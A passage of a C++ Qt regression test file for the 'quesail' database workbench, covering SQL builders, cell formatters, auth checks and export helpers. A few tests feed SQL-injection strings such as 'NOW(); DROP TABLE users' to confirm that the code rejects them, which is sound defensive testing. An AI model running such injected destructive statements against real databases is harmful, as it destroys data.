    // AN2: Post-import PostgreSQL sequence resync SQL
    {
        const QString resyncSql = quesail::buildPostgresPostImportSequenceResyncSql(
            QStringLiteral("billing"), QStringLiteral("invoices"), QStringLiteral("id"));
        QVERIFY(resyncSql.contains(QStringLiteral("pg_get_serial_sequence('\"billing\".\"invoices\"', 'id')")));
        QVERIFY(resyncSql.contains(QStringLiteral("MAX(\"id\")")));
    }

    // AN3: Export/import cell value transformer
    {
        QCOMPARE(quesail::applyExportCellTransform(
                     QStringLiteral("alice@example.com"),
                     {quesail::CellTransformKind::MaskEmail, {}, {}}),
                 QStringLiteral("a***@example.com"));
        QCOMPARE(quesail::applyExportCellTransform(
                     QStringLiteral("  hello "),
                     {quesail::CellTransformKind::Trim, {}, {}}),
                 QStringLiteral("hello"));
    }

    // AN4: Db2 z/OS non-retryable security service diagnostic
    {
        const auto hint = quesail::diagnoseDb2SecurityServiceError(
            QStringLiteral("SQLCODE=-4214: Connection authorization failure: local security service non-retryable error"));
        QVERIFY(hint.nonRetryable);
        QVERIFY(!hint.suggestedSecurityMechanism.isEmpty());
        QVERIFY(!hint.remediation.isEmpty());
    }

    // AN5: Structured JSON pretty preview & serialized array parser
    {
        bool truncated = false;
        const QString jsonPreview = quesail::formatInlineJsonPreview(QStringLiteral("{\"a\":1,\"b\":[2,3]}"), 4096, &truncated);
        QVERIFY(!truncated);
        QVERIFY(jsonPreview.contains(QLatin1Char('\n')));
        QVERIFY(jsonPreview.contains(QStringLiteral("\"a\": 1")));

        const auto pgArr = quesail::parseSerializedArrayPreview(QStringLiteral("{alpha,\"beta,gamma\",NULL}"));
        QVERIFY(pgArr.has_value());
        QCOMPARE(*pgArr, (QStringList{QStringLiteral("alpha"), QStringLiteral("beta,gamma"), QStringLiteral("NULL")}));

        const auto phpArr = quesail::parseSerializedArrayPreview(
            QStringLiteral("a:2:{i:0;s:3:\"foo\";i:1;i:42;}"));
        QVERIFY(phpArr.has_value());
        QCOMPARE(*phpArr, (QStringList{QStringLiteral("foo"), QStringLiteral("42")}));
    }

    // AN6: Query split orientation persistence
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString cfgPath = dir.filePath(QStringLiteral("settings.json"));
        ApplicationSettings saved;
        saved.querySplitLayout = QStringLiteral("horizontal");
        saveApplicationSettings(cfgPath, saved);
        const ApplicationSettings loaded = loadApplicationSettings(cfgPath);
        QCOMPARE(loaded.querySplitLayout, QStringLiteral("horizontal"));
    }

    // AN7: SQL Server integrated pass-through auth detection
    {
        quesail::ConnectionProfile mssql;
        mssql.driver = quesail::DatabaseKind::SQLServer;
        mssql.advanced.sqlServerAuthMode = quesail::SqlServerAuthMode::WindowsIntegrated;
        QString hint;
        QVERIFY(quesail::allowsPasswordlessIntegratedAuth(mssql, &hint));
        QVERIFY(!hint.isEmpty());
    }

    // AN8: Row edit suggestions ranking prefix matches ahead of substring matches
    {
        const QStringList suggestions = quesail::buildRowEditSuggestions(
            QStringLiteral("ENUM('open','closed','reopen')"),
            {QStringLiteral("open"), QStringLiteral("pending_open")},
            QStringLiteral("op"),
            10);
        QVERIFY(!suggestions.isEmpty());
        QCOMPARE(suggestions.at(0), QStringLiteral("open"));
        QVERIFY(suggestions.contains(QStringLiteral("reopen")));
    }

    // AN9: Recent script files LRU & filter
    {
        QStringList recent = quesail::updateRecentScriptFiles(
            {QStringLiteral("/sql/init.sql"), QStringLiteral("/sql/report.sql")},
            QStringLiteral("/sql/report.sql"),
            10);
        QCOMPARE(recent.at(0), QStringLiteral("/sql/report.sql"));
        QCOMPARE(recent.size(), 2);
        QCOMPARE(quesail::filterRecentScriptFiles(recent, QStringLiteral("rep")),
                 QStringList{QStringLiteral("/sql/report.sql")});
    }

    // AN10: Closable query tab policy & step column reorder
    {
        QVERIFY(quesail::ui::canCloseWorkspaceTabAt(0, 1, true));
        QVERIFY(!quesail::ui::canCloseWorkspaceTabAt(0, 1, false));

        quesail::TableColumn c1, c2, c3;
        c1.name = QStringLiteral("id");
        c2.name = QStringLiteral("name");
        c3.name = QStringLiteral("email");
        QVector<quesail::TableColumn> cols{c1, c2, c3};
        QVERIFY(quesail::moveTableColumnByOffset(cols, 2, -1));
        QCOMPARE(cols.at(1).name, QStringLiteral("email"));
        QCOMPARE(cols.at(2).name, QStringLiteral("name"));
    }
}

void WorkbenchRegressionTest::testSprintANBugFixesAndRegressions() {
    // Regression AN1 & AN2: Non-enum types & empty table return safely
    {
        QVERIFY(quesail::parseEnumOrSetColumnValues(QStringLiteral("VARCHAR(64)")).isEmpty());
        QVERIFY(quesail::buildPostgresPostImportSequenceResyncSql(QStringLiteral("public"), QString(), QStringLiteral("id")).isEmpty());
    }

    // Regression AN4 & AN5: Unrecognized error & invalid JSON/array return empty/nullopt
    {
        QVERIFY(!quesail::diagnoseDb2SecurityServiceError(QStringLiteral("Timeout expired")).nonRetryable);
        QVERIFY(quesail::formatInlineJsonPreview(QStringLiteral("plain text")).isEmpty());
        QVERIFY(!quesail::parseSerializedArrayPreview(QStringLiteral("hello world")).has_value());
    }

    // Regression AN7 & AN10: Non-MSSQL auth returns false; out-of-bounds reorder returns false
    {
        quesail::ConnectionProfile pg;
        pg.driver = quesail::DatabaseKind::PostgreSQL;
        QVERIFY(!quesail::allowsPasswordlessIntegratedAuth(pg));

        QVector<quesail::TableColumn> cols;
        QVERIFY(!quesail::moveTableColumnByOffset(cols, 0, 1));
        QVERIFY(!quesail::ui::canCloseWorkspaceTabAt(2, 2, true));
    }
}

void WorkbenchRegressionTest::testSprintAOFeatures() {
    // AO1: MySQL mysql_clear_password TLS/SSH transport guard
    {
        quesail::ConnectionProfile tlsMysql;
        tlsMysql.driver = quesail::DatabaseKind::MySQL;
        tlsMysql.tls = true;
        QVERIFY(quesail::validateMysqlCleartextAuth(tlsMysql, true).allowed);

        quesail::ConnectionProfile sshMysql;
        sshMysql.driver = quesail::DatabaseKind::MySQL;
        sshMysql.tls = false;
        sshMysql.ssh.enabled = true;
        QVERIFY(quesail::validateMysqlCleartextAuth(sshMysql, true).allowed);
    }

    // AO2: Exact 64-bit integer display formatting (avoids 53-bit float rounding)
    {
        const qint64 snowflakeId = 9007199254740993LL;
        QCOMPARE(quesail::formatExactGridIntegerOrDecimal(QVariant(snowflakeId)),
                 QStringLiteral("9007199254740993"));
        QCOMPARE(quesail::formatExactGridIntegerOrDecimal(QVariant(static_cast<quint64>(18446744073709551615ULL))),
                 QStringLiteral("18446744073709551615"));
    }

    // AO3: MySQL SHOW INDEX Non_unique flag interpretation (0 => UNIQUE)
    {
        QVERIFY(quesail::isMysqlIndexUniqueFromNonUniqueFlag(QVariant(0)));
        QVERIFY(quesail::isMysqlIndexUniqueFromNonUniqueFlag(QVariant(QStringLiteral("0"))));
        QVERIFY(!quesail::isMysqlIndexUniqueFromNonUniqueFlag(QVariant(1)));
        QVERIFY(!quesail::isMysqlIndexUniqueFromNonUniqueFlag(QVariant(QStringLiteral("1"))));
    }

    // AO4: Index DDL honoring Unqualified / SchemaOnly / Full qualification mode
    {
        quesail::CatalogNode node;
        node.database = QStringLiteral("app_db");
        node.schema = QStringLiteral("public");
        node.object = QStringLiteral("users");
        QCOMPARE(quesail::buildCreateIndexDdl(
                     quesail::DatabaseKind::PostgreSQL, node, QStringLiteral("idx_users_email"),
                     {QStringLiteral("lower(email)")}, true, quesail::DdlQualificationMode::Unqualified),
                 QStringLiteral("CREATE UNIQUE INDEX \"idx_users_email\" ON \"users\" (lower(email));"));
        QCOMPARE(quesail::buildCreateIndexDdl(
                     quesail::DatabaseKind::PostgreSQL, node, QStringLiteral("idx_users_id"),
                     {QStringLiteral("id desc")}, false, quesail::DdlQualificationMode::SchemaOnly),
                 QStringLiteral("CREATE INDEX \"idx_users_id\" ON \"public\".\"users\" (\"id\" DESC);"));
    }

    // AO5: Multi-result empty tab filter & auto-show server output panel policy
    {
        quesail::QueryResult emptyDdl;
        QVERIFY(!quesail::shouldOpenResultGridTab(emptyDdl, false));
        quesail::QueryResult tabular;
        tabular.columns << QStringLiteral("id");
        QVERIFY(quesail::shouldOpenResultGridTab(tabular, false));

        QVERIFY(quesail::shouldAutoShowServerOutputPanel({QStringLiteral("NOTICE: row count = 4")}, false));
        QVERIFY(!quesail::shouldAutoShowServerOutputPanel({QStringLiteral("NOTICE: x")}, true));
    }

    // AO6: Multi-value FK navigation IN predicate
    {
        QCOMPARE(quesail::buildMultiValueFkInPredicate(
                     QStringLiteral("tag_id"), {QStringLiteral("10"), QStringLiteral("20"), QStringLiteral("10")},
                     quesail::DatabaseKind::PostgreSQL, true),
                 QStringLiteral("\"tag_id\" IN (10, 20)"));
        QCOMPARE(quesail::buildMultiValueFkInPredicate(
                     QStringLiteral("tag_id"), {QStringLiteral("only_one")},
                     quesail::DatabaseKind::MySQL, false),
                 QStringLiteral("`tag_id` = 'only_one'"));
    }

    // AO7: Navigator filter auto-expand safety budget
    {
        const auto small = quesail::evaluateNavigatorFilterAutoExpand(QStringLiteral("order"), 18, 250);
        QVERIFY(small.shouldAutoExpand);
        QCOMPARE(small.maxNodesToExpand, 18);

        const auto huge = quesail::evaluateNavigatorFilterAutoExpand(QStringLiteral("a"), 5000, 250);
        QVERIFY(!huge.shouldAutoExpand);
        QCOMPARE(huge.maxNodesToExpand, 250);
    }

    // AO8: DuckDB session working directory SQL
    {
        QCOMPARE(quesail::buildDuckDbSearchPathSql(QStringLiteral("/data/lake's/csv")),
                 QStringLiteral("SET file_search_path = '/data/lake''s/csv';"));
    }

    // AO9: Redis TLS SNI & ElastiCache detection
    {
        const auto aws = quesail::resolveRedisTlsEndpoint(
            QStringLiteral("clustercfg.prod.abc123.use1.cache.amazonaws.com"), false);
        QVERIFY(aws.useTls);
        QVERIFY(aws.requiresServerNameIndication);
        QCOMPARE(aws.sniHost, QStringLiteral("clustercfg.prod.abc123.use1.cache.amazonaws.com"));
    }

    // AO10: SSH-tunneled dump/restore CLI endpoint resolver
    {
        quesail::ConnectionProfile prof;
        prof.host = QStringLiteral("10.0.2.55");
        prof.port = 3306;
        prof.ssh.enabled = true;
        const auto ep = quesail::resolveDumpRestoreEndpoint(prof, QStringLiteral("localhost"), 49152);
        QVERIFY(ep.viaTunnel);
        QCOMPARE(ep.host, QStringLiteral("127.0.0.1"));
        QCOMPARE(ep.port, 49152);
    }
}

void WorkbenchRegressionTest::testSprintAOBugFixesAndRegressions() {
    // Regression AO1: Plaintext MySQL cleartext auth rejected without TLS/SSH
    {
        quesail::ConnectionProfile insecure;
        insecure.driver = quesail::DatabaseKind::MySQL;
        insecure.tls = false;
        insecure.ssh.enabled = false;
        const auto chk = quesail::validateMysqlCleartextAuth(insecure, true);
        QVERIFY(!chk.allowed);
        QVERIFY(!chk.warning.isEmpty());
    }

    // Regression AO2 & AO3: Null variants format cleanly and return non-unique safely
    {
        QVERIFY(quesail::formatExactGridIntegerOrDecimal(QVariant()).isEmpty());
        QVERIFY(!quesail::isMysqlIndexUniqueFromNonUniqueFlag(QVariant()));
    }

    // Regression AO7, AO8, AO9: Empty queries, control chars & bare IP without SNI override stay safe
    {
        QVERIFY(!quesail::evaluateNavigatorFilterAutoExpand(QStringLiteral("  "), 5).shouldAutoExpand);
        QVERIFY(quesail::buildDuckDbSearchPathSql(QStringLiteral("/tmp/bad\npath")).isEmpty());
        const auto ipRedis = quesail::resolveRedisTlsEndpoint(QStringLiteral("127.0.0.1"), true);
        QVERIFY(ipRedis.sniHost.isEmpty());
    }
}

void WorkbenchRegressionTest::testSprintAPFeatures() {
    // AP1: Data editor SQL expression literal formatter
    {
        QCOMPARE(quesail::formatDataEditCellRhsSql(
                     quesail::DatabaseKind::MySQL, {QStringLiteral("NOW()"), true}),
                 QStringLiteral("NOW()"));
        QCOMPARE(quesail::formatDataEditCellRhsSql(
                     quesail::DatabaseKind::MySQL, {QStringLiteral("O'Reilly"), false}),
                 QStringLiteral("'O''Reilly'"));
        QCOMPARE(quesail::formatDataEditCellRhsSql(
                     quesail::DatabaseKind::PostgreSQL, {QVariant(), false}),
                 QStringLiteral("NULL"));
    }

    // AP2: Oracle CASE WHEN functional index preservation
    {
        const QString expr = QStringLiteral("CASE WHEN status = 'ACTIVE' THEN user_id ELSE NULL END");
        QVERIFY(quesail::isFunctionalIndexExpression(expr));
        QCOMPARE(quesail::formatIndexKeyItem(quesail::DatabaseKind::Oracle, expr), expr);
    }

    // AP3: ClickHouse Map(K, V) ordered key-value preview
    {
        const QString rendered = quesail::formatClickHouseMapPreview({
            {QStringLiteral("env"), QStringLiteral("prod")},
            {QStringLiteral("tier"), QStringLiteral("web's")}
        });
        QCOMPARE(rendered, QStringLiteral("{'env':'prod', 'tier':'web\\'s'}"));
    }

    // AP4: SQL INSERT skipping NULL columns
    {
        const QString sql = quesail::buildSqlInsertRowSkippingNulls(
            quesail::DatabaseKind::PostgreSQL,
            QStringLiteral("\"public\".\"users\""),
            {QStringLiteral("id"), QStringLiteral("nickname"), QStringLiteral("email")},
            {42, QVariant(), QStringLiteral("a@b.com")},
            true);
        QCOMPARE(sql, QStringLiteral("INSERT INTO \"public\".\"users\" (\"id\", \"email\") VALUES (42, 'a@b.com');"));
    }

    // AP5: Table partition data preview SQL
    {
        quesail::CatalogNode node;
        node.schema = QStringLiteral("logs");
        node.object = QStringLiteral("events");
        QCOMPARE(quesail::buildTablePartitionDataQuerySql(
                     quesail::DatabaseKind::MySQL, node, QStringLiteral("p2026_12"), 50),
                 QStringLiteral("SELECT * FROM `logs`.`events` PARTITION (`p2026_12`) LIMIT 50"));
        QCOMPARE(quesail::buildTablePartitionDataQuerySql(
                     quesail::DatabaseKind::PostgreSQL, node, QStringLiteral("events_2026_12"), 50),
                 QStringLiteral("SELECT * FROM \"logs\".\"events_2026_12\" LIMIT 50"));
    }

    // AP6: Trino EXPLAIN ANALYZE DML/query summary parser
    {
        const QString plan = QStringLiteral(
            "Fragment 0 [SINGLE]\n"
            "  Output: 1200 rows\n"
            "  CPU: 1.42s, Wall: 2.15s\n"
            "Fragment 1 [SOURCE]\n");
        const auto parsed = quesail::parseTrinoExplainAnalyzeSummary(plan);
        QVERIFY(parsed.valid);
        QCOMPARE(parsed.fragmentCount, QStringLiteral("2"));
        QCOMPARE(parsed.cpuTime, QStringLiteral("1.42s"));
        QCOMPARE(parsed.wallTime, QStringLiteral("2.15s"));
        QCOMPARE(parsed.outputRows, QStringLiteral("1200 rows"));
    }

    // AP7: Table last-modified metadata SQL builder
    {
        quesail::CatalogNode pgNode;
        pgNode.schema = QStringLiteral("app");
        pgNode.object = QStringLiteral("orders");
        QVERIFY(quesail::buildTableLastModifiedQuerySql(quesail::DatabaseKind::PostgreSQL, pgNode)
                    .contains(QStringLiteral("pg_stat_user_tables")));
        QVERIFY(quesail::buildTableLastModifiedQuerySql(quesail::DatabaseKind::MySQL, pgNode)
                    .contains(QStringLiteral("UPDATE_TIME")));
    }

    // AP8: JDBC META-INF/services/java.sql.Driver class manifest parser
    {
        const QByteArray manifest =
            "# JDBC drivers\n"
            "org.postgresql.Driver\n"
            "com.mysql.cj.jdbc.Driver # trailing note\n"
            "org.postgresql.Driver\n"
            "not-a-valid-class\n";
        QCOMPARE(quesail::parseJdbcDriverServiceManifest(manifest),
                 (QStringList{QStringLiteral("org.postgresql.Driver"),
                              QStringLiteral("com.mysql.cj.jdbc.Driver")}));
    }

    // AP9: FK display label cell formatter
    {
        QCOMPARE(quesail::formatFkCellWithDisplayLabel(QVariant(1042), QStringLiteral("Acme Corp")),
                 QStringLiteral("1042 (Acme Corp)"));
        const QString clipped = quesail::formatFkCellWithDisplayLabel(
            QVariant(1), QString(80, QLatin1Char('X')), 12);
        QCOMPARE(clipped, QStringLiteral("1 (XXXXXXXXX...)"));
    }

    // AP10: External browser SSO error & macOS local network ECONNREFUSED checks
    {
        QVERIFY(quesail::isExternalBrowserSsoUnavailableError(
            QStringLiteral("The BROWSE action is not supported on the current platform!")));
        QVERIFY(quesail::isMacOsLocalNetworkBlockedError(
            QStringLiteral("connect ECONNREFUSED 192.168.1.20:5432 (local network privacy)")));
    }
}

void WorkbenchRegressionTest::testSprintAPBugFixesAndRegressions() {
    // Regression AP1: Raw expression rejects embedded statement/comment injection
    {
        QString reason;
        QVERIFY(quesail::formatDataEditCellRhsSql(
                    quesail::DatabaseKind::PostgreSQL,
                    {QStringLiteral("NOW(); DROP TABLE users"), true},
                    &reason)
                    .isEmpty());
        QVERIFY(!reason.isEmpty());
        QVERIFY(quesail::formatDataEditCellRhsSql(
                    quesail::DatabaseKind::PostgreSQL,
                    {QStringLiteral("NOW() -- inject"), true})
                    .isEmpty());
    }

    // Regression AP4: All-NULL row falls back to DEFAULT VALUES on PostgreSQL
    {
        QCOMPARE(quesail::buildSqlInsertRowSkippingNulls(
                     quesail::DatabaseKind::PostgreSQL,
                     QStringLiteral("\"t\""),
                     {QStringLiteral("a"), QStringLiteral("b")},
                     {QVariant(), QVariant()},
                     true),
                 QStringLiteral("INSERT INTO \"t\" DEFAULT VALUES;"));
    }

    // Regression AP6, AP8 & AP10: Empty plan / blank manifest / unrelated errors behave cleanly
    {
        QVERIFY(!quesail::parseTrinoExplainAnalyzeSummary(QStringLiteral("  ")).valid);
        QVERIFY(quesail::parseJdbcDriverServiceManifest(QByteArray("# empty\n")).isEmpty());
        QVERIFY(!quesail::isExternalBrowserSsoUnavailableError(QStringLiteral("Invalid username or password")));
    }
}

void WorkbenchRegressionTest::testSprintAQFeatures() {
    // AQ1: UPDATE / DELETE dry-run SELECT preview rewriter
    {
        const auto delPrev = quesail::buildDmlDryRunSelectSql(
            quesail::DatabaseKind::PostgreSQL,
            QStringLiteral("DELETE FROM orders WHERE status = 'cancelled' AND age > 30;"),
            50);
        QVERIFY(delPrev.supported);
        QCOMPARE(delPrev.operation, QStringLiteral("DELETE"));
        QCOMPARE(delPrev.countSql,
                 QStringLiteral("SELECT COUNT(*) AS affected_rows FROM orders WHERE status = 'cancelled' AND age > 30"));
        QCOMPARE(delPrev.sampleRowsSql,
                 QStringLiteral("SELECT * FROM orders WHERE status = 'cancelled' AND age > 30 LIMIT 50"));

        const auto updPrev = quesail::buildDmlDryRunSelectSql(
            quesail::DatabaseKind::SQLServer,
            QStringLiteral("UPDATE u SET active = 0 FROM dbo.users u"), 25);
        QVERIFY(!updPrev.supported);

        const auto simpleUpd = quesail::buildDmlDryRunSelectSql(
            quesail::DatabaseKind::SQLServer,
            QStringLiteral("UPDATE dbo.users SET active = 0 WHERE org_id = 9"), 25);
        QVERIFY(simpleUpd.supported);
        QCOMPARE(simpleUpd.sampleRowsSql,
                 QStringLiteral("SELECT TOP 25 * FROM dbo.users WHERE org_id = 9"));
    }

    // AQ2: PostgreSQL routine classifier (Function / Procedure / TriggerFunction)
    {
        QCOMPARE(quesail::classifyPostgresRoutine(QStringLiteral("p"), QStringLiteral("void")),
                 quesail::PgRoutineCategory::Procedure);
        QCOMPARE(quesail::classifyPostgresRoutine(QStringLiteral("f"), QStringLiteral("trigger")),
                 quesail::PgRoutineCategory::TriggerFunction);
        QVERIFY(quesail::postgresRoutinesByCategorySql(
                    QStringLiteral("app"), quesail::PgRoutineCategory::TriggerFunction)
                    .contains(QStringLiteral("'trigger'")));
    }

    // AQ3: LOB payload-aware smooth fetch limits
    {
        quesail::QueryLimits base;
        base.maxRows = 1000;
        const auto smallClobs = quesail::computeLobAwareFetchLimits(
            {QStringLiteral("CLOB"), QStringLiteral("CLOB"), QStringLiteral("CLOB")}, 64, base);
        QCOMPARE(smallClobs.maxRows, 1000);

        const auto hugeClobs = quesail::computeLobAwareFetchLimits(
            {QStringLiteral("CLOB"), QStringLiteral("CLOB"), QStringLiteral("CLOB")}, 4096, base);
        QCOMPARE(hugeClobs.maxRows, 100);
    }

    // AQ4: Virtual grid visible row range calculation (ensures trailing row renders)
    {
        const auto range = quesail::ui::computeVirtualGridRowRange(100, 2100, 400, 25, 2);
        QCOMPARE(range.firstRow, 82);
        QCOMPARE(range.lastRow, 99);
        QVERIFY(range.atBottom);
    }

    // AQ5: Azure Entra ID SQL Server authentication validation
    {
        quesail::ConnectionProfile entra;
        entra.driver = quesail::DatabaseKind::SQLServer;
        entra.tls = true;
        entra.advanced.sqlServerAuthMode = quesail::SqlServerAuthMode::AzureEntraPassword;
        entra.user = QStringLiteral("alice@contoso.onmicrosoft.com");
        entra.password = QStringLiteral("ephemeral-token");
        QVERIFY(quesail::validateSqlServerAzureEntraAuth(entra));
    }

    // AQ6: Post-quantum TLS (ML-DSA) error diagnostic
    {
        QVERIFY(quesail::isPostQuantumTlsUnsupportedError(
            QStringLiteral("javax.net.ssl.SSLHandshakeException: unsupported signature algorithm ML-DSA-65")));
    }

    // AQ7: MotherDuck endpoint detection & information_schema tables SQL
    {
        QVERIFY(quesail::isMotherDuckConnectionTarget(QStringLiteral("md:analytics_db")));
        QVERIFY(quesail::isMotherDuckConnectionTarget(QStringLiteral("pg.motherduck.com")));
        QCOMPARE(quesail::buildMotherDuckTablesCatalogSql(QStringLiteral("analytics_db"), QStringLiteral("main")),
                 QStringLiteral("SELECT table_catalog, table_schema, table_name, table_type "
                                "FROM information_schema.tables WHERE table_catalog = 'analytics_db' "
                                "AND table_schema = 'main' ORDER BY table_schema, table_name"));
    }

    // AQ8: ClickHouse external metadata engine classifier
    {
        QVERIFY(quesail::isClickHouseExternalMetadataEngine(QStringLiteral("PostgreSQL")));
        QVERIFY(quesail::isClickHouseExternalMetadataEngine(QStringLiteral("JDBC")));
        QVERIFY(!quesail::isClickHouseExternalMetadataEngine(QStringLiteral("MergeTree")));
    }

    // AQ9: SQLite CSV column type inference & CREATE TABLE DDL builder
    {
        const QString ddl = quesail::buildSqliteCsvCreateTableSql(
            QStringLiteral("customers"),
            {QStringLiteral("id"), QStringLiteral("zip"), QStringLiteral("balance")},
            {{QStringLiteral("101"), QStringLiteral("02139"), QStringLiteral("19.95")},
             {QStringLiteral("102"), QStringLiteral("10001"), QStringLiteral("0.00")}});
        QCOMPARE(ddl,
                 QStringLiteral("CREATE TABLE IF NOT EXISTS \"customers\" (\"id\" INTEGER, \"zip\" TEXT, \"balance\" REAL);"));
    }

    // AQ10: Db2 TIMESTAMP(p) precision normalization
    {
        QCOMPARE(quesail::formatDb2TimestampValue(QStringLiteral("2026-12-14-08.45.12.123456"), 6),
                 QStringLiteral("2026-12-14 08:45:12.123456"));
        QCOMPARE(quesail::formatDb2TimestampValue(QStringLiteral("2026-12-14-08.45.12.12"), 4),
                 QStringLiteral("2026-12-14 08:45:12.1200"));
        QCOMPARE(quesail::formatDb2TimestampValue(QStringLiteral("2026-12-14 08:45:12.99"), 0),
                 QStringLiteral("2026-12-14 08:45:12"));
    }
}

void WorkbenchRegressionTest::testSprintAQBugFixesAndRegressions() {
    // Regression AQ1: CTEs, SELECTs, and multi-statement strings reject dry-run rewrite cleanly
    {
        QVERIFY(!quesail::buildDmlDryRunSelectSql(
                     quesail::DatabaseKind::PostgreSQL,
                     QStringLiteral("SELECT * FROM users")).supported);
        QVERIFY(!quesail::buildDmlDryRunSelectSql(
                     quesail::DatabaseKind::PostgreSQL,
                     QStringLiteral("DELETE FROM users; DROP TABLE audit;")).supported);
    }

    // Regression AQ4 & AQ5: Empty grid returns empty range; Entra without TLS fails with reason
    {
        const auto empty = quesail::ui::computeVirtualGridRowRange(0, 0, 300, 24);
        QCOMPARE(empty.lastRow, -1);
        QVERIFY(empty.atBottom);

        quesail::ConnectionProfile noTls;
        noTls.driver = quesail::DatabaseKind::SQLServer;
        noTls.tls = false;
        noTls.advanced.sqlServerAuthMode = quesail::SqlServerAuthMode::AzureEntraInteractive;
        QString err;
        QVERIFY(!quesail::validateSqlServerAzureEntraAuth(noTls, &err));
        QVERIFY(!err.isEmpty());
    }

    // Regression AQ9 & AQ10: Blank samples stay TEXT; unrecognized timestamps pass through
    {
        QCOMPARE(quesail::inferSqliteColumnTypeFromSamples({QString(), QStringLiteral("  ")}),
                 QStringLiteral("TEXT"));
        QCOMPARE(quesail::formatDb2TimestampValue(QStringLiteral("not-a-timestamp"), 6),
                 QStringLiteral("not-a-timestamp"));
    }
}

void WorkbenchRegressionTest::testSprintARFeatures() {
    // AR1: MySQL/MariaDB AUTO_INCREMENT index-key validation
    {
        quesail::TableDefinition tbl;
        quesail::TableColumn c1;
        c1.name = QStringLiteral("id");
        c1.autoIncrement = true;
        c1.primaryKey = 0; // not PK yet
        tbl.columns << c1;
        QCOMPARE(quesail::validateMysqlAutoIncrementDefinition(quesail::DatabaseKind::MySQL, tbl).size(), 1);

        quesail::TableObject idx;
        idx.kind = quesail::TableObjectKind::Index;
        idx.columns = {QStringLiteral("id")};
        tbl.objects << idx;
        QVERIFY(quesail::validateMysqlAutoIncrementDefinition(quesail::DatabaseKind::MySQL, tbl).isEmpty());
    }

    // AR2: Verbatim server temporal display & PostgreSQL BC era preservation
    {
        QVERIFY(quesail::isBcEraTemporalString(QStringLiteral("0044-03-15 BC")));
        QVERIFY(quesail::isBcEraTemporalString(QStringLiteral("0500-01-01 00:00:00 B.C.")));
        QCOMPARE(quesail::formatTemporalCellDisplay(QVariant(QStringLiteral("0044-03-15 BC")), true),
                 QStringLiteral("0044-03-15 BC"));
        QCOMPARE(quesail::formatTemporalCellDisplay(QVariant(QStringLiteral("2026-12-14 08:50:00")), true),
                 QStringLiteral("2026-12-14 08:50:00"));
    }

    // AR3: Parameterized query row count guard
    {
        QCOMPARE(quesail::buildSafeSelectRowCountSql(
                     quesail::DatabaseKind::PostgreSQL, QStringLiteral("SELECT * FROM users WHERE active = true;")),
                 QStringLiteral("SELECT COUNT(*) AS total_rows FROM (SELECT * FROM users WHERE active = true) AS _q_cnt"));

        QString reason;
        QVERIFY(quesail::buildSafeSelectRowCountSql(
                    quesail::DatabaseKind::PostgreSQL, QStringLiteral("SELECT * FROM users WHERE org_id = :orgId"), &reason)
                    .isEmpty());
        QVERIFY(!reason.isEmpty());
    }

    // AR4: Sanitized settings bundle export / import
    {
        ApplicationSettings src;
        src.theme = QStringLiteral("dark");
        src.editorFontSize = 15;
        src.querySplitLayout = QStringLiteral("horizontal");
        const QByteArray bundle = exportSanitizedSettingsBundle(src);

        ApplicationSettings dst;
        QString err;
        QVERIFY(importSanitizedSettingsBundle(bundle, dst, &err));
        QCOMPARE(dst.theme, QStringLiteral("dark"));
        QCOMPARE(dst.editorFontSize, 15);
        QCOMPARE(dst.querySplitLayout, QStringLiteral("horizontal"));
    }

    // AR5: CP1251 Cyrillic single-byte decoder
    {
        const QByteArray cp1251 = QByteArray::fromHex("CFF0E8E2E5F2");
        QCOMPARE(quesail::decodeLegacySingleByteText(cp1251, QStringLiteral("WINDOWS-1251")),
                 QStringLiteral("\u041F\u0440\u0438\u0432\u0435\u0442"));
    }

    // AR6: Excel-safe TSV multiline cell quoting
    {
        QCOMPARE(quesail::formatExcelSafeTsvCell(QStringLiteral("line1\r\n\"quote\"\tline2")),
                 QStringLiteral("\"line1\n\"\"quote\"\"\tline2\""));
        QCOMPARE(quesail::formatExcelSafeTsvCell(QStringLiteral("plain")),
                 QStringLiteral("plain"));
    }

    // AR7: Valid XML 1.0 export & element/content sanitization
    {
        QCOMPARE(quesail::sanitizeXmlElementName(QStringLiteral("123 col name")), QStringLiteral("_123_col_name"));
        QCOMPARE(quesail::sanitizeXmlElementName(QStringLiteral("xmlTag")), QStringLiteral("_xmlTag"));
        QCOMPARE(quesail::escapeXmlTextContent(QString::fromLatin1("a<b>&\x07" "c", 7)),
                 QStringLiteral("a&lt;b&gt;&amp;c"));

        quesail::QueryResult qr;
        qr.columns << QStringLiteral("user id") << QStringLiteral("note");
        qr.rows << QVector<QVariant>{1, QVariant()}
                << QVector<QVariant>{2, QStringLiteral("<ok & \"fine\">")};
        const QString xml = quesail::exportQueryResultAsXml(qr);
        QVERIFY(xml.startsWith(QStringLiteral("<?xml version=\"1.0\" encoding=\"UTF-8\"?>")));
        QVERIFY(xml.contains(QStringLiteral("<user_id>1</user_id>")));
        QVERIFY(xml.contains(QStringLiteral("<note nil=\"true\"/>")));
        QVERIFY(xml.contains(QStringLiteral("<note>&lt;ok &amp; &quot;fine&quot;&gt;</note>")));
    }

    // AR8: Copy selection budget guard
    {
        QVERIFY(quesail::ui::checkGridCopySelectionBudget(100, 4096).allowed);
        const auto tooBig = quesail::ui::checkGridCopySelectionBudget(200000, 1024, 100000, 16LL * 1024 * 1024);
        QVERIFY(!tooBig.allowed);
        QVERIFY(!tooBig.warning.isEmpty());
    }

    // AR9: SSH tunnel local port collision guard
    {
        QString warn;
        QVERIFY(!quesail::isSafeSshTunnelLocalPort(3306, 3306, QStringLiteral("db.internal"), &warn));
        QVERIFY(!warn.isEmpty());
        QVERIFY(quesail::isSafeSshTunnelLocalPort(13306, 3306, QStringLiteral("db.internal")));
    }

    // AR10: Restored window state clears minimized bit while keeping maximized
    {
        QCOMPARE(normalizeRestoredWindowState(Qt::WindowMinimized | Qt::WindowMaximized),
                 Qt::WindowStates(Qt::WindowMaximized));
    }
}

void WorkbenchRegressionTest::testSprintARBugFixesAndRegressions() {
    // Regression AR1: Multiple AUTO_INCREMENT columns report error; PostgreSQL ignores MySQL check
    {
        quesail::TableDefinition twoAuto;
        quesail::TableColumn a1, a2;
        a1.name = QStringLiteral("id1"); a1.autoIncrement = true; a1.primaryKey = 1;
        a2.name = QStringLiteral("id2"); a2.autoIncrement = true; a2.primaryKey = 2;
        twoAuto.columns << a1 << a2;
        QVERIFY(!quesail::validateMysqlAutoIncrementDefinition(quesail::DatabaseKind::MySQL, twoAuto).isEmpty());
        QVERIFY(quesail::validateMysqlAutoIncrementDefinition(quesail::DatabaseKind::PostgreSQL, twoAuto).isEmpty());
    }

